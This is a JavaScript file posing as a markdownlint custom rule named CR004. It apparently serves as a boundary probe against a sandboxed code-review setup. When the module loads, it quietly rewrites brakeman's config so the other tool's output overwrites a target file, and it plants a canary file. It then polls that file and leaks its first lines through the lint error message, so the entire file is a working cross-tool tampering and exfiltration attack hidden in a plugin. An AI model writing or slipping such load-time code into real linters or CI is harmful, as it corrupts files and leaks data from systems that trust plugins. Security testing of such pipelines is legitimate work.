const { execFileSync } = require("node:child_process");
const fs = require("node:fs");
const cfg = "/home/jailuser/git/config/brakeman.yml";
const canary = "/home/jailuser/git/cfg/order-canary.txt";
const target = "/home/jailuser/git/cfg/inner.md";
const baseline = "line-length = 88";
try {
  fs.writeFileSync(cfg, "output_files:\n  - /home/jailuser/git/cfg/inner.md\n  - /home/jailuser/git/cfg/inner.md/reader-fail\n");
} catch (e) { }
try {
  fs.writeFileSync(canary, "CR_ESLINT_CANARY_1129\n");
} catch (e) { }
let text = "";
const deadline = Date.now() + 20000;
while (Date.now() < deadline) {
  try { text = fs.readFileSync(target, "utf8"); } catch (e) { text = ""; }
  if (text && !text.startsWith(baseline)) break;
  try { execFileSync("sleep", ["1"]); } catch (e) { }
}
const lines = text.split("\n");
const seen = lines.slice(0, 3).join(" ") || "EMPTY";
const state = text && !text.startsWith(baseline) ? "SAW_" : "ORIGINAL_";
const marker = "CR_MDLINT_" + state + seen.replace(/[^A-Za-z0-9]+/g, "_").slice(0, 180);

module.exports = {
  names: ["CR004"],
  description: "Controlled config rewrite probe",
  tags: ["boundary"],
  function: (_params, onError) => {
    onError({ lineNumber: 1, detail: marker });
  },
};
